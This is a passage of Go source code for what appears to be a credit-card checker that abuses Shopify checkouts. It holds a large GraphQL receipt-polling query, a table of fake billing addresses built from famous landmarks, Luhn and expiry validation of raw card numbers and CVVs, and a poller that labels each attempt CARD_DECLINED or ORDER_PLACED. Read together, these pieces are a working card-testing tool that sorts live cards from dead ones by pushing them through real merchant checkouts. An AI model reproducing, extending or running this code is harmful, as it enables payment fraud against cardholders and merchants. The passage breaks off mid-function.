const queryPoll = `query PollForReceipt($receiptId:ID!,$sessionToken:String!){receipt(receiptId:$receiptId,sessionInput:{sessionToken:$sessionToken}){...ReceiptDetails __typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token redirectUrl confirmationPage{url shouldRedirect __typename}orderStatusPageUrl shopPay shopPayInstallments analytics{checkoutCompletedEventId emitConversionEvent __typename}poNumber orderIdentity{buyerIdentifier id __typename}customerId isFirstOrder eligibleForMarketingOptIn purchaseOrder{...ReceiptPurchaseOrder __typename}orderCreationStatus{__typename}paymentDetails{paymentCardBrand creditCardLastFourDigits paymentAmount{amount currencyCode __typename}paymentGateway financialPendingReason paymentDescriptor buyerActionInfo{...on MultibancoBuyerActionInfo{entity reference __typename}__typename}__typename}shopAppLinksAndResources{mobileUrl qrCodeUrl canTrackOrderUpdates shopInstallmentsViewSchedules shopInstallmentsMobileUrl installmentsHighlightEligible mobileUrlAttributionPayload shopAppEligible shopAppQrCodeKillswitch shopPayOrder buyerHasShopApp buyerHasShopPay orderUpdateOptions __typename}postPurchasePageUrl postPurchasePageRequested postPurchaseVaultedPaymentMethodStatus paymentFlexibilityPaymentTermsTemplate{__typename dueDate dueInDays id translatedName type}__typename}...on ProcessingReceipt{id purchaseOrder{...ReceiptPurchaseOrder __typename}pollDelay __typename}...on WaitingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}...on CompletePaymentChallengeV2{challengeType challengeData __typename}__typename}timeout{millisecondsRemaining __typename}__typename}...on FailedReceipt{id processingError{...on InventoryClaimFailure{__typename}...on InventoryReservationFailure{__typename}...on OrderCreationFailure{paymentsHaveBeenReverted __typename}...on OrderCreationSchedulingFailure{__typename}...on PaymentFailed{code messageUntranslated hasOffsitePaymentMethod __typename}...on DiscountUsageLimitExceededFailure{__typename}...on CustomerPersistenceFailure{__typename}__typename}__typename}__typename}fragment ReceiptPurchaseOrder on PurchaseOrder{__typename sessionToken totalAmountToPay{amount currencyCode __typename}checkoutCompletionTarget delivery{...on PurchaseOrderDeliveryTerms{deliveryLines{__typename availableOn deliveryStrategy{handle title description methodType brandedPromise{handle logoUrl lightThemeLogoUrl darkThemeLogoUrl lightThemeCompactLogoUrl darkThemeCompactLogoUrl name __typename}pickupLocation{...on PickupInStoreLocation{name address{address1 address2 city countryCode zoneCode postalCode phone coordinates{latitude longitude __typename}__typename}instructions __typename}...on PickupPointLocation{address{address1 address2 address3 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}__typename}carrierCode carrierName name carrierLogoUrl fromDeliveryOptionGenerator __typename}__typename}deliveryPromisePresentmentTitle{short long __typename}deliveryStrategyBreakdown{__typename amount{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}discountRecurringCycleLimit excludeFromDeliveryOptionPrice targetMerchandise{...on PurchaseOrderMerchandiseLine{stableId quantity{...on PurchaseOrderMerchandiseQuantityByItem{items __typename}__typename}merchandise{...on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}legacyFee __typename}...on PurchaseOrderBundleLineComponent{stableId quantity merchandise{...on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}__typename}...on PurchaseOrderLineComponent{stableId quantity componentCapabilities componentSource merchandise{...on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}__typename}__typename}}__typename}lineAmount{amount currencyCode __typename}lineAmountAfterDiscounts{amount currencyCode __typename}destinationAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}__typename}groupType targetMerchandise{...on PurchaseOrderMerchandiseLine{stableId quantity{...on PurchaseOrderMerchandiseQuantityByItem{items __typename}__typename}merchandise{...on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}legacyFee __typename}...on PurchaseOrderBundleLineComponent{stableId quantity merchandise{...on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}__typename}...on PurchaseOrderLineComponent{stableId componentCapabilities componentSource quantity merchandise{...on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}__typename}__typename}}__typename}__typename}deliveryExpectations{__typename brandedPromise{name logoUrl handle lightThemeLogoUrl darkThemeLogoUrl __typename}deliveryStrategyHandle deliveryExpectationPresentmentTitle{short long __typename}returnability{returnable __typename}}payment{...on PurchaseOrderPaymentTerms{billingAddress{__typename...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}}paymentLines{amount{amount currencyCode __typename}postPaymentMessage dueAt paymentMethod{...on DirectPaymentMethod{sessionId paymentMethodIdentifier vaultingAgreement creditCard{brand lastDigits __typename}billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}__typename}...on CustomerCreditCardPaymentMethod{brand displayLastDigits token deletable defaultPaymentMethod requiresCvvConfirmation firstDigits billingAddress{...on StreetAddress{address1 address2 city company countryCode firstName lastName phone postalCode zoneCode __typename}__typename}__typename}...on PurchaseOrderGiftCardPaymentMethod{balance{amount currencyCode __typename}code __typename}...on WalletPaymentMethod{name walletContent{...on ShopPayWalletContent{billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}sessionToken paymentMethodIdentifier paymentMethod paymentAttributes __typename}...on PaypalWalletContent{billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}email payerId token expiresAt __typename}...on ApplePayWalletContent{billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}data signature version __typename}...on GooglePayWalletContent{billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}signature signedMessage protocolVersion __typename}...on FacebookPayWalletContent{billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}containerData containerId mode __typename}...on ShopifyInstallmentsWalletContent{autoPayEnabled billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}disclosureDetails{evidence id type __typename}installmentsToken sessionToken creditCard{brand lastDigits __typename}__typename}__typename}__typename}...on WalletsPlatformPaymentMethod{name walletParams __typename}...on LocalPaymentMethod{paymentMethodIdentifier name displayName billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}additionalParameters{...on IdealPaymentMethodParameters{bank __typename}__typename}__typename}...on PaymentOnDeliveryMethod{additionalDetails paymentInstructions paymentMethodIdentifier billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}__typename}...on OffsitePaymentMethod{paymentMethodIdentifier name billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}__typename}...on ManualPaymentMethod{additionalDetails name paymentInstructions id paymentMethodIdentifier billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}__typename}...on CustomPaymentMethod{additionalDetails name paymentInstructions id paymentMethodIdentifier billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}__typename}...on DeferredPaymentMethod{orderingIndex displayName __typename}...on PaypalBillingAgreementPaymentMethod{token billingAddress{...on StreetAddress{address1 address2 city company countryCode firstName lastName phone postalCode zoneCode __typename}__typename}__typename}...on RedeemablePaymentMethod{redemptionSource redemptionContent{...on ShopCashRedemptionContent{redemptionPaymentOptionKind billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}__typename}redemptionId __typename}...on CustomRedemptionContent{redemptionAttributes{key value __typename}maskedIdentifier paymentMethodIdentifier __typename}...on StoreCreditRedemptionContent{storeCreditAccountId __typename}__typename}__typename}...on CustomOnsitePaymentMethod{paymentMethodIdentifier name __typename}__typename}__typename}__typename}__typename}buyerIdentity{...on PurchaseOrderBuyerIdentityTerms{contactMethod{...on PurchaseOrderEmailContactMethod{email __typename}...on PurchaseOrderSMSContactMethod{phoneNumber __typename}__typename}marketingConsent{...on PurchaseOrderEmailContactMethod{email __typename}...on PurchaseOrderSMSContactMethod{phoneNumber __typename}__typename}__typename}customer{__typename...on GuestProfile{presentmentCurrency countryCode market{id handle __typename}__typename}...on DecodedCustomerProfile{id presentmentCurrency fullName firstName lastName countryCode email imageUrl acceptsSmsMarketing acceptsEmailMarketing ordersCount phone __typename}...on BusinessCustomerProfile{checkoutExperienceConfiguration{editableShippingAddress __typename}id presentmentCurrency fullName firstName lastName acceptsSmsMarketing acceptsEmailMarketing countryCode imageUrl email ordersCount phone market{id handle __typename}__typename}}purchasingCompany{company{id externalId name __typename}contact{locationCount __typename}location{id externalId name __typename}__typename}__typename}merchandise{taxesIncluded merchandiseLines{stableId legacyFee merchandise{...ProductVariantSnapshotMerchandiseDetails __typename}lineAllocations{checkoutPriceAfterDiscounts{amount currencyCode __typename}checkoutPriceAfterLineDiscounts{amount currencyCode __typename}checkoutPriceBeforeReductions{amount currencyCode __typename}quantity stableId totalAmountAfterDiscounts{amount currencyCode __typename}totalAmountAfterLineDiscounts{amount currencyCode __typename}totalAmountBeforeReductions{amount currencyCode __typename}discountAllocations{__typename amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}}unitPrice{measurement{referenceUnit referenceValue __typename}price{amount currencyCode __typename}__typename}__typename}lineComponents{...PurchaseOrderBundleLineComponent __typename}components{...PurchaseOrderLineComponent __typename}quantity{__typename...on PurchaseOrderMerchandiseQuantityByItem{items __typename}}recurringTotal{fixedPrice{__typename amount currencyCode}fixedPriceCount interval intervalCount recurringPrice{__typename amount currencyCode}title __typename}lineAmount{__typename amount currencyCode}__typename}__typename}tax{totalTaxAmountV2{__typename amount currencyCode}totalDutyAmount{amount currencyCode __typename}totalTaxAndDutyAmount{amount currencyCode __typename}totalAmountIncludedInTarget{amount currencyCode __typename}__typename}discounts{lines{...PurchaseOrderDiscountLineFragment __typename}__typename}legacyRepresentProductsAsFees totalSavings{amount currencyCode __typename}subtotalBeforeTaxesAndShipping{amount currencyCode __typename}legacySubtotalBeforeTaxesShippingAndFees{amount currencyCode __typename}legacyAggregatedMerchandiseTermsAsFees{title description total{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}landedCostDetails{incotermInformation{incoterm reason __typename}__typename}optionalDuties{buyerRefusesDuties refuseDutiesPermitted __typename}dutiesIncluded tip{tipLines{amount{amount currencyCode __typename}__typename}__typename}hasOnlyDeferredShipping note{customAttributes{key value __typename}message __typename}shopPayArtifact{optIn{vaultPhone __typename}__typename}recurringTotals{fixedPrice{amount currencyCode __typename}fixedPriceCount interval intervalCount recurringPrice{amount currencyCode __typename}title __typename}checkoutTotalBeforeTaxesAndShipping{__typename amount currencyCode}checkoutTotal{__typename amount currencyCode}checkoutTotalTaxes{__typename amount currencyCode}subtotalBeforeReductions{__typename amount currencyCode}deferredTotal{amount{__typename...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}}dueAt subtotalAmount{__typename...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}}taxes{__typename...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}}__typename}metafields{key namespace value valueType:type __typename}}fragment ProductVariantSnapshotMerchandiseDetails on ProductVariantSnapshot{variantId options{name value __typename}productTitle title productUrl untranslatedTitle untranslatedSubtitle sellingPlan{name id digest deliveriesPerBillingCycle prepaid subscriptionDetails{billingInterval billingIntervalCount billingMaxCycles deliveryInterval deliveryIntervalCount __typename}__typename}deferredAmount{amount currencyCode __typename}digest giftCard image{altText one:url(transform:{maxWidth:64,maxHeight:64})two:url(transform:{maxWidth:128,maxHeight:128})four:url(transform:{maxWidth:256,maxHeight:256})__typename}price{amount currencyCode __typename}productId productType properties{...MerchandiseProperties __typename}requiresShipping sku taxCode taxable vendor weight{unit value __typename}__typename}fragment MerchandiseProperties on MerchandiseProperty{name value{...on MerchandisePropertyValueString{string:value __typename}...on MerchandisePropertyValueInt{int:value __typename}...on MerchandisePropertyValueFloat{float:value __typename}...on MerchandisePropertyValueBoolean{boolean:value __typename}...on MerchandisePropertyValueJson{json:value __typename}__typename}visible __typename}fragment DiscountDetailsFragment on Discount{...on CustomDiscount{title description presentationLevel allocationMethod targetSelection targetType signature signatureUuid type value{...on PercentageValue{percentage __typename}...on FixedAmountValue{appliesOnEachItem fixedAmount{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}__typename}__typename}...on CodeDiscount{title code presentationLevel allocationMethod message targetSelection targetType value{...on PercentageValue{percentage __typename}...on FixedAmountValue{appliesOnEachItem fixedAmount{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}__typename}__typename}...on DiscountCodeTrigger{code __typename}...on AutomaticDiscount{presentationLevel title allocationMethod message targetSelection targetType value{...on PercentageValue{percentage __typename}...on FixedAmountValue{appliesOnEachItem fixedAmount{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}__typename}__typename}__typename}fragment PurchaseOrderBundleLineComponent on PurchaseOrderBundleLineComponent{stableId merchandise{...ProductVariantSnapshotMerchandiseDetails __typename}lineAllocations{checkoutPriceAfterDiscounts{amount currencyCode __typename}checkoutPriceAfterLineDiscounts{amount currencyCode __typename}checkoutPriceBeforeReductions{amount currencyCode __typename}quantity stableId totalAmountAfterDiscounts{amount currencyCode __typename}totalAmountAfterLineDiscounts{amount currencyCode __typename}totalAmountBeforeReductions{amount currencyCode __typename}discountAllocations{__typename amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index}unitPrice{measurement{referenceUnit referenceValue __typename}price{amount currencyCode __typename}__typename}__typename}quantity recurringTotal{fixedPrice{__typename amount currencyCode}fixedPriceCount interval intervalCount recurringPrice{__typename amount currencyCode}title __typename}totalAmount{__typename amount currencyCode}__typename}fragment PurchaseOrderLineComponent on PurchaseOrderLineComponent{stableId componentCapabilities componentSource merchandise{...ProductVariantSnapshotMerchandiseDetails __typename}lineAllocations{checkoutPriceAfterDiscounts{amount currencyCode __typename}checkoutPriceAfterLineDiscounts{amount currencyCode __typename}checkoutPriceBeforeReductions{amount currencyCode __typename}quantity stableId totalAmountAfterDiscounts{amount currencyCode __typename}totalAmountAfterLineDiscounts{amount currencyCode __typename}totalAmountBeforeReductions{amount currencyCode __typename}discountAllocations{__typename amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index}unitPrice{measurement{referenceUnit referenceValue __typename}price{amount currencyCode __typename}__typename}__typename}quantity recurringTotal{fixedPrice{__typename amount currencyCode}fixedPriceCount interval intervalCount recurringPrice{__typename amount currencyCode}title __typename}totalAmount{__typename amount currencyCode}__typename}fragment PurchaseOrderDiscountLineFragment on PurchaseOrderDiscountLine{discount{...DiscountDetailsFragment __typename}lineAmount{amount currencyCode __typename}deliveryAllocations{amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index stableId targetType __typename}merchandiseAllocations{amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index stableId targetType __typename}__typename}
`

// Address holds a physical or billing address record.
type Address struct {
	Address1    string `json:"address1"`
	Address2    string `json:"address2,omitempty"`
	City        string `json:"city"`
	PostalCode  string `json:"postalCode"`
	ZoneCode    string `json:"zoneCode"`
	CountryCode string `json:"countryCode"`
	Phone       string `json:"phone"`
}

// C2C maps currency codes to default country codes. Populate as needed.
var C2C = map[string]string{
	"USD": "US",
	"CAD": "CA",
	"INR": "IN",
	"AED": "AE",
	"HKD": "HK",
	"GBP": "GB",
	"CHF": "CH",
	"AUD": "AU",
	"EUR": "DE",
	"JPY": "JP",
	"SGD": "SG",
	"CNY": "CN",
	"NZD": "NZ",
	"MXN": "MX",
	"SEK": "SE",
	"NOK": "NO",
	"DKK": "DK",
}

// book maps country codes to known valid address books. Populate as needed.
var book = map[string][]Address{
	"US": {
		{Address1: "350 Fifth Ave", City: "New York", PostalCode: "10118", ZoneCode: "NY", CountryCode: "US", Phone: "2125550100"},
		{Address1: "233 S Wacker Dr", City: "Chicago", PostalCode: "60606", ZoneCode: "IL", CountryCode: "US", Phone: "3125550147"},
		{Address1: "1 Apple Park Way", City: "Cupertino", PostalCode: "95014", ZoneCode: "CA", CountryCode: "US", Phone: "4085550100"},
		{Address1: "888 Brickell Ave", City: "Miami", PostalCode: "33131", ZoneCode: "FL", CountryCode: "US", Phone: "3055550189"},
		{Address1: "100 Main St", City: "Houston", PostalCode: "77002", ZoneCode: "TX", CountryCode: "US", Phone: "7135550142"},
		{Address1: "3180 W Sahara Ave", City: "Las Vegas", PostalCode: "89102", ZoneCode: "NV", CountryCode: "US", Phone: "7025550198"},
		{Address1: "700 N Brand Blvd", City: "Glendale", PostalCode: "91203", ZoneCode: "CA", CountryCode: "US", Phone: "8185550173"},
		{Address1: "1600 Pennsylvania Ave", City: "Washington", PostalCode: "20500", ZoneCode: "DC", CountryCode: "US", Phone: "2025550100"},
	},
	"CA": {
		{Address1: "88 Queen St W", City: "Toronto", PostalCode: "M5H 2M4", ZoneCode: "ON", CountryCode: "CA", Phone: "4165550198"},
		{Address1: "1055 W Georgia St", City: "Vancouver", PostalCode: "V6E 3P3", ZoneCode: "BC", CountryCode: "CA", Phone: "6045550100"},
		{Address1: "1000 De La Commune", City: "Montreal", PostalCode: "H2L 1X3", ZoneCode: "QC", CountryCode: "CA", Phone: "5145550145"},
		{Address1: "10123 99 St NW", City: "Edmonton", PostalCode: "T5J 3H1", ZoneCode: "AB", CountryCode: "CA", Phone: "7805550110"},
	},
	"GB": {
		{Address1: "221B Baker St", City: "London", PostalCode: "NW1 6XE", ZoneCode: "ENG", CountryCode: "GB", Phone: "2079460123"},
		{Address1: "1 Piccadilly", City: "London", PostalCode: "W1J 0DA", ZoneCode: "ENG", CountryCode: "GB", Phone: "2074990234"},
		{Address1: "30 St Mary Axe", City: "London", PostalCode: "EC3A 8BF", ZoneCode: "ENG", CountryCode: "GB", Phone: "2070717234"},
		{Address1: "12 George St", City: "Edinburgh", PostalCode: "EH2 2PF", ZoneCode: "SCT", CountryCode: "GB", Phone: "1315550102"},
		{Address1: "5 Park Place", City: "Cardiff", PostalCode: "CF10 3DP", ZoneCode: "WLS", CountryCode: "GB", Phone: "2920550191"},
	},
	"AU": {
		{Address1: "1 Martin Place", City: "Sydney", PostalCode: "2000", ZoneCode: "NSW", CountryCode: "AU", Phone: "291234567"},
		{Address1: "120 Collins St", City: "Melbourne", PostalCode: "3000", ZoneCode: "VIC", CountryCode: "AU", Phone: "396541234"},
		{Address1: "45 Eagle St", City: "Brisbane", PostalCode: "4000", ZoneCode: "QLD", CountryCode: "AU", Phone: "732210000"},
		{Address1: "250 St Georges Tce", City: "Perth", PostalCode: "6000", ZoneCode: "WA", CountryCode: "AU", Phone: "893211234"},
	},
	"IN": {
		{Address1: "221B MG Road", City: "Mumbai", PostalCode: "400001", ZoneCode: "MH", CountryCode: "IN", Phone: "2222625757"},
		{Address1: "15 Brigade Road", City: "Bangalore", PostalCode: "560001", ZoneCode: "KA", CountryCode: "IN", Phone: "8022221000"},
		{Address1: "10 Connaught Place", City: "New Delhi", PostalCode: "110001", ZoneCode: "DL", CountryCode: "IN", Phone: "1123341234"},
		{Address1: "32 Anna Salai", City: "Chennai", PostalCode: "600002", ZoneCode: "TN", CountryCode: "IN", Phone: "4428415678"},
		{Address1: "1 Park St", City: "Kolkata", PostalCode: "700016", ZoneCode: "WB", CountryCode: "IN", Phone: "3322001234"},
	},
	"AE": {
		{Address1: "Burj Khalifa Tower", City: "Dubai", PostalCode: "0000", ZoneCode: "DU", CountryCode: "AE", Phone: "97143231234"},
		{Address1: "Al Maryah Island", City: "Abu Dhabi", PostalCode: "0000", ZoneCode: "AZ", CountryCode: "AE", Phone: "97126969696"},
		{Address1: "Hamdan St 55", City: "Dubai", PostalCode: "0000", ZoneCode: "DU", CountryCode: "AE", Phone: "97143551234"},
	},
	"HK": {
		{Address1: "88 Queensway", City: "Admiralty", PostalCode: "999077", ZoneCode: "HK", CountryCode: "HK", Phone: "85228689111"},
		{Address1: "Nathan Road 100", City: "Kowloon", PostalCode: "999077", ZoneCode: "KL", CountryCode: "HK", Phone: "85227216688"},
	},
	"CN": {
		{Address1: "8 Zhongguancun St", City: "Beijing", PostalCode: "100080", ZoneCode: "11", CountryCode: "CN", Phone: "1062512345"},
		{Address1: "100 Century Ave", City: "Shanghai", PostalCode: "200120", ZoneCode: "31", CountryCode: "CN", Phone: "2150504000"},
	},
	"CH": {
		{Address1: "Gotthardstrasse 17", City: "Zurich", PostalCode: "8002", ZoneCode: "ZH", CountryCode: "CH", Phone: "442012000"},
		{Address1: "Rue du Rhone 48", City: "Geneva", PostalCode: "1204", ZoneCode: "GE", CountryCode: "CH", Phone: "227083300"},
	},
	"DE": {
		{Address1: "Unter den Linden 77", City: "Berlin", PostalCode: "10117", ZoneCode: "BE", CountryCode: "DE", Phone: "3020450"},
		{Address1: "Maximilianstr 5", City: "Munich", PostalCode: "80539", ZoneCode: "BY", CountryCode: "DE", Phone: "8921230"},
		{Address1: "Kaiserstr 10", City: "Frankfurt", PostalCode: "60311", ZoneCode: "HE", CountryCode: "DE", Phone: "6921230"},
	},
	"FR": {
		{Address1: "1 Ave des Champs-Elysees", City: "Paris", PostalCode: "75008", ZoneCode: "IDF", CountryCode: "FR", Phone: "140695000"},
		{Address1: "20 Rue de la Paix", City: "Paris", PostalCode: "75002", ZoneCode: "IDF", CountryCode: "FR", Phone: "1423333"},
		{Address1: "3 Quai Sarrail", City: "Lyon", PostalCode: "69006", ZoneCode: "ARA", CountryCode: "FR", Phone: "472406040"},
	},
	"NL": {
		{Address1: "Dam 1", City: "Amsterdam", PostalCode: "1012 JS", ZoneCode: "NH", CountryCode: "NL", Phone: "2055000200"},
		{Address1: "Binnenhof 1A", City: "The Hague", PostalCode: "2513 AA", ZoneCode: "ZH", CountryCode: "NL", Phone: "703564434"},
	},
	"SG": {
		{Address1: "1 Raffles Place", City: "Singapore", PostalCode: "048616", ZoneCode: "SG", CountryCode: "SG", Phone: "65350001"},
		{Address1: "8 Marina View", City: "Singapore", PostalCode: "018960", ZoneCode: "SG", CountryCode: "SG", Phone: "65350002"},
	},
	"JP": {
		{Address1: "2-1 Marunouchi", City: "Tokyo", PostalCode: "100-0005", ZoneCode: "13", CountryCode: "JP", Phone: "332138888"},
		{Address1: "1-chome Namba", City: "Osaka", PostalCode: "542-0076", ZoneCode: "27", CountryCode: "JP", Phone: "662414101"},
	},
	"MX": {
		{Address1: "Paseo de la Reforma 505", City: "Mexico City", PostalCode: "06600", ZoneCode: "CMX", CountryCode: "MX", Phone: "55550100"},
		{Address1: "Av Constitucion 1065", City: "Monterrey", PostalCode: "64000", ZoneCode: "NLE", CountryCode: "MX", Phone: "8183330100"},
	},
	"SE": {
		{Address1: "Drottninggatan 53", City: "Stockholm", PostalCode: "111 21", ZoneCode: "AB", CountryCode: "SE", Phone: "86790000"},
	},
	"NO": {
		{Address1: "Karl Johans Gate 22", City: "Oslo", PostalCode: "0026", ZoneCode: "03", CountryCode: "NO", Phone: "22341000"},
	},
	"DK": {
		{Address1: "Stroget 5", City: "Copenhagen", PostalCode: "1001", ZoneCode: "84", CountryCode: "DK", Phone: "33150000"},
	},
	"NZ": {
		{Address1: "1 Queen St", City: "Auckland", PostalCode: "1010", ZoneCode: "AUK", CountryCode: "NZ", Phone: "93090000"},
		{Address1: "148 Lambton Quay", City: "Wellington", PostalCode: "6011", ZoneCode: "WGN", CountryCode: "NZ", Phone: "44990000"},
		{Address1: "75 Cashel St", City: "Christchurch", PostalCode: "8011", ZoneCode: "CAN", CountryCode: "NZ", Phone: "33660000"},
		{Address1: "50 Princes St", City: "Dunedin", PostalCode: "9016", ZoneCode: "OTA", CountryCode: "NZ", Phone: "34774000"},
	},
	"DEFAULT": {
		{Address1: "350 Fifth Ave", City: "New York", PostalCode: "10118", ZoneCode: "NY", CountryCode: "US", Phone: "2125550100"},
		{Address1: "233 S Wacker Dr", City: "Chicago", PostalCode: "60606", ZoneCode: "IL", CountryCode: "US", Phone: "3125550147"},
		{Address1: "1 Apple Park Way", City: "Cupertino", PostalCode: "95014", ZoneCode: "CA", CountryCode: "US", Phone: "4085550100"},
		{Address1: "888 Brickell Ave", City: "Miami", PostalCode: "33131", ZoneCode: "FL", CountryCode: "US", Phone: "3055550189"},
	},
}

// UAProfile stores user-agent and client-hint attributes.
// addCookies merges src into dst, replacing existing cookies with the same
// name. Plain append duplicated cookie names ("Cookie: a=1; a=2"), which the
// Shopify checkout treats as an invalid session.
func addCookies(dst *[]*http.Cookie, src []*http.Cookie) {
	for _, c := range src {
		replaced := false
		for i, old := range *dst {
			if old.Name == c.Name {
				(*dst)[i] = c
				replaced = true
				break
			}
		}
		if !replaced {
			*dst = append(*dst, c)
		}
	}
}

// stackTail trims a panic stack to something loggable.
func stackTail() string {
	s := debug.Stack()
	if len(s) > 600 {
		s = s[:600]
	}
	return string(s)
}

// luhnValid filters junk cards before they burn the 10-request upstream flow.
func luhnValid(digits string) bool {
	sum, alt := 0, false
	for i := len(digits) - 1; i >= 0; i-- {
		d := int(digits[i] - '0')
		if d < 0 || d > 9 {
			return false
		}
		if alt {
			d *= 2
			if d > 9 {
				d -= 9
			}
		}
		sum += d
		alt = !alt
	}
	return sum%10 == 0
}

func allDigits(s string) bool {
	if s == "" {
		return false
	}
	for _, r := range s {
		if r < '0' || r > '9' {
			return false
		}
	}
	return true
}

// normalizeCheckInput validates card fields at the API boundary; "29"-style
// years used to be forwarded raw and came back as invalid-year declines.
func normalizeCheckInput(req *CheckRequest) (cc, mes, ano, cvv string, err error) {
	cc = strings.ReplaceAll(strings.TrimSpace(req.CC), " ", "")
	if !allDigits(cc) || len(cc) < 12 || len(cc) > 19 || !luhnValid(cc) {
		return "", "", "", "", fmt.Errorf("invalid card number (luhn)")
	}
	mi, perr := strconv.Atoi(strings.TrimSpace(req.Mes))
	if perr != nil || mi < 1 || mi > 12 {
		return "", "", "", "", fmt.Errorf("invalid expiry month")
	}
	mes = fmt.Sprintf("%02d", mi)
	ai, yerr := strconv.Atoi(strings.TrimSpace(req.Ano))
	if yerr != nil {
		return "", "", "", "", fmt.Errorf("invalid expiry year")
	}
	if ai < 100 {
		if ai <= 69 {
			ai += 2000
		} else {
			ai += 1900
		}
	}
	if ai < 2026 || ai > 2100 {
		return "", "", "", "", fmt.Errorf("card expired")
	}
	ano = strconv.Itoa(ai)
	cvv = strings.TrimSpace(req.CVV)
	if !allDigits(cvv) || len(cvv) < 3 || len(cvv) > 4 {
		return "", "", "", "", fmt.Errorf("invalid cvv")
	}
	return cc, mes, ano, cvv, nil
}

// variantItemID keeps cart/add.js happy: numeric ids as numbers, string ids
// (gid://…) passed through. Atoi used to turn non-numeric ids into 0.
func variantItemID(variantID string) interface{} {
	if n, err := strconv.Atoi(variantID); err == nil && n > 0 {
		return n
	}
	return variantID
}

// variantIDString renders variant ids without scientific notation —
// products.json ids arrive as JSON numbers and %v turned 46533063409716
// into 4.6533063409716e+13, which cart/add.js rejects with "expected
// String to be a id".
func variantIDString(v interface{}) string {
	switch t := v.(type) {
	case float64:
		return strconv.FormatInt(int64(t), 10)
	case string:
		return t
	case int64:
		return strconv.FormatInt(t, 10)
	case json.Number:
		return t.String()
	default:
		return fmt.Sprintf("%v", t)
	}
}

// pollAfterSeconds extracts Throttled.pollAfter — number, string or
// {"seconds": n} depending on schema version.
func pollAfterSeconds(result map[string]interface{}) float64 {
	v, ok := result["pollAfter"]
	if !ok || v == nil {
		return 0
	}
	switch t := v.(type) {
	case float64:
		return t
	case string:
		if f, err := strconv.ParseFloat(t, 64); err == nil {
			return f
		}
	case map[string]interface{}:
		if s, ok := t["seconds"].(float64); ok {
			return s
		}
	}
	return 0
}

// pollReceipt polls PollForReceipt up to 4x. handled=true carries the verdict;
// handled=false means the poll expired without a terminal receipt. Replaces
// four copy-pasted loops.
func pollReceipt(ctx context.Context, client *http.Client, cookies *[]*http.Cookie, graphqlURL, sst, rid string, headers map[string]string) (bool, string) {
	params := map[string]string{"operationName": "PollForReceipt"}
	data := map[string]interface{}{
		"query":         queryPoll,
		"variables":     map[string]interface{}{"receiptId": rid, "sessionToken": sst},
		"operationName": "PollForReceipt",
	}
	finalText := ""
	for i := 0; i < 4; i++ {
		time.Sleep(1 * time.Second)
		_, finalText, _ = makeGraphQLRequest(ctx, client, cookies, graphqlURL, params, headers, data, 1)
		if isCaptchaRequired(finalText) {
			return true, "CARD_DECLINED"
		}
		var pj map[string]interface{}
		if err := json.Unmarshal([]byte(finalText), &pj); err == nil {
			if prd, ok := pj["data"].(map[string]interface{})["receipt"].(map[string]interface{}); ok && prd != nil {
				ptn, _ := prd["__typename"].(string)
				if ptn == "ProcessedReceipt" {
					return true, "ORDER_PLACED"
				} else if ptn == "FailedReceipt" {
					pe, _ := prd["processingError"].(map[string]interface{})
